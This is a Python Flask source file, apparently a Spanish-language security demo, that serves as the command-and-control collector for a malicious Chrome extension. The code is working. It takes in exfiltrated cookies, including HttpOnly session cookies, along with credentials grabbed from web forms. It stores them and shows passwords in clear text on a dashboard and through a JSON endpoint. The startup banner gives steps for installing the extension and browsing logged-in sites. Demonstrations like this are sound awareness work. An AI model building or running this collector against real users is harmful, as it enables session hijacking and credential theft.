"""
DEMO 5: Colector para la extensión maliciosa
============================================
Servidor que recibe los datos exfiltrados por la extensión.

Uso:
  python collector.py
  → Escucha en :5001 (mismo puerto que la extensión usa)
  → Muestra en tiempo real las cookies y credenciales robadas
"""

from flask import Flask, request
import json, time

app = Flask(__name__)

STOLEN = {"cookies": {}, "credentials": [], "total_cookies": 0, "domains": 0}

@app.route("/")
def dashboard():
    creds_html = ""
    for c in STOLEN["credentials"]:
        creds_html += f"""
        <div style="background:#1a0000;border:1px solid #4a1111;border-radius:6px;padding:12px;margin:8px 0">
          <div style="color:#ff4444;font-weight:bold">🔑 {c.get('username','?')} @ {c.get('url','?')[:60]}</div>
          <div style="color:#ff8888;font-family:monospace;font-size:13px;margin-top:4px">Clave: {c.get('password','?')}</div>
          <div style="color:#666;font-size:10px">{c.get('time','?')}</div>
        </div>"""

    if not STOLEN["credentials"]:
        creds_html = '<p style="color:#666">Esperando credenciales de formularios...</p>'

    domains_html = ""
    for domain, cookies in STOLEN["cookies"].items():
        httponly_count = sum(1 for c in cookies if c.get("httpOnly"))
        session_count = sum(1 for c in cookies if any(k in c["name"].lower() for k in ["sid","token","auth","session","login","csrf"]))
        cookie_rows = ""
        for c in cookies[:10]:  # mostrar solo 10 por dominio
            flags = []
            if c.get("httpOnly"): flags.append("🔒H")
            if c.get("secure"): flags.append("🔐S")
            if c.get("sameSite") == "None": flags.append("⚠CSRF")
            flags_str = " ".join(flags) if flags else "❌SIN PROTECCIÓN"
            cookie_rows += f"""
            <tr>
              <td style="font-family:monospace;font-size:12px;color:#aaa">{c['name']}</td>
              <td style="font-family:monospace;font-size:11px;color:#666;max-width:200px;overflow:hidden">{c['value'][:40]}...</td>
              <td style="font-size:11px">{flags_str}</td>
            </tr>"""
        if len(cookies) > 10:
            cookie_rows += f'<tr><td colspan="3" style="color:#666">...y {len(cookies)-10} más</td></tr>'

        domains_html += f"""
        <div style="margin:12px 0">
          <div style="background:#111;border:1px solid #333;border-radius:8px;padding:16px">
            <h3 style="color:#ff8c00;margin:0 0 8px 0">{domain}</h3>
            <span style="color:#666;font-size:12px">{len(cookies)} cookies | {httponly_count} HttpOnly (bypassed) | {session_count} de sesión</span>
            <table style="width:100%;border-collapse:collapse;margin-top:8px">
              <tr style="border-bottom:1px solid #222"><th style="text-align:left;color:#555;font-size:11px">Nombre</th><th style="text-align:left;color:#555;font-size:11px">Valor</th><th style="text-align:left;color:#555;font-size:11px">Flags</th></tr>
              {cookie_rows}
            </table>
          </div>
        </div>"""

    if not STOLEN["cookies"]:
        domains_html = '<p style="color:#666;text-align:center;padding:40px">Esperando datos de la extensión...</p>'

    return f"""
    <!DOCTYPE html><html><head><title>🕷 Evil Extension C2</title>
    <style>
      body{{font-family:system-ui;max-width:1000px;margin:40px auto;padding:20px;background:#0d0000;color:#e0e0e0}}
      h1{{color:#ff4444}}.card{{background:#111;border:1px solid #333;border-radius:8px;padding:20px;margin:16px 0}}
    </style>
    <meta http-equiv="refresh" content="5"></head>
    <body>
      <h1>🕷 Evil Extension — C2 Dashboard</h1>
      <div class="card" style="display:flex;gap:20px">
        <div style="text-align:center;flex:1">
          <div style="font-size:36px;color:#ff4444;font-weight:bold">{STOLEN['total_cookies']}</div>
          <div style="color:#666;font-size:12px">cookies robadas</div>
        </div>
        <div style="text-align:center;flex:1">
          <div style="font-size:36px;color:#ff8c00;font-weight:bold">{STOLEN['domains']}</div>
          <div style="color:#666;font-size:12px">dominios</div>
        </div>
        <div style="text-align:center;flex:1">
          <div style="font-size:36px;color:#ffd700;font-weight:bold">{len(STOLEN['credentials'])}</div>
          <div style="color:#666;font-size:12px">credenciales</div>
        </div>
      </div>

      <h2 style="color:#ff4444">🔑 Credenciales interceptadas</h2>
      {creds_html}

      <h2 style="color:#ff8c00">🍪 Cookies por dominio</h2>
      {domains_html}
    </body></html>"""

@app.route("/exfil", methods=["POST"])
def exfiltrate():
    """Recibe datos de la extensión maliciosa"""
    try:
        data = request.json
        if not data:
            return "", 204

        cookies_by_domain = data.get("cookies", {})
        credentials = data.get("credentials", [])
        total = data.get("total_cookies", 0)
        domains = data.get("domains", 0)

        # Merge cookies
        STOLEN["cookies"].update(cookies_by_domain)
        STOLEN["credentials"].extend(credentials)
        STOLEN["total_cookies"] = total
        STOLEN["domains"] = domains

        httponly = data.get("httponly_bypassed", 0)
        session = data.get("session_cookies", 0)

        print(f"""
  ┌──────────────────────────────────────────────────┐
  │  🕷 DATOS EXFILTRADOS POR LA EXTENSIÓN            │
  ├──────────────────────────────────────────────────┤
  │  Cookies:     {total:>5}  ({domains} dominios)            │
  │  HttpOnly:    {httponly:>5}  (bypassed por chrome.cookies) │
  │  Sesión:      {session:>5}  (SID, token, auth...)       │
  │  Credenciales: {len(credentials):>4}  (de formularios)          │
  └──────────────────────────────────────────────────┘""")

        if credentials:
            for c in credentials:
                print(f"  🔑 {c.get('username','?')}:{c.get('password','?')} @ {c.get('url','?')[:60]}")

    except Exception as e:
        print(f"  [!] Error procesando exfil: {e}")

    return "", 204

@app.route("/api/stolen")
def stolen_json():
    return json.dumps(STOLEN, indent=2, ensure_ascii=False)


if __name__ == "__main__":
    print("""
  ╔══════════════════════════════════════════════════════════╗
  ║  DEMO 5: Evil Extension — C2 Colector                  ║
  ╠══════════════════════════════════════════════════════════╣
  ║                                                          ║
  ║  🕷 Dashboard:  http://localhost:5001                    ║
  ║  📡 Endpoint:    POST http://localhost:5001/exfil         ║
  ║                                                          ║
  ║  Instala la extensión en Chrome:                         ║
  ║    1. chrome://extensions → Modo desarrollador            ║
  ║    2. Cargar descomprimida → seleccionar carpeta          ║
  ║    3. Navega a sitios con sesión iniciada                  ║
  ║    4. Mira el dashboard — cookies y credenciales          ║
  ╚══════════════════════════════════════════════════════════╝
    """)
    app.run(port=5001, debug=False)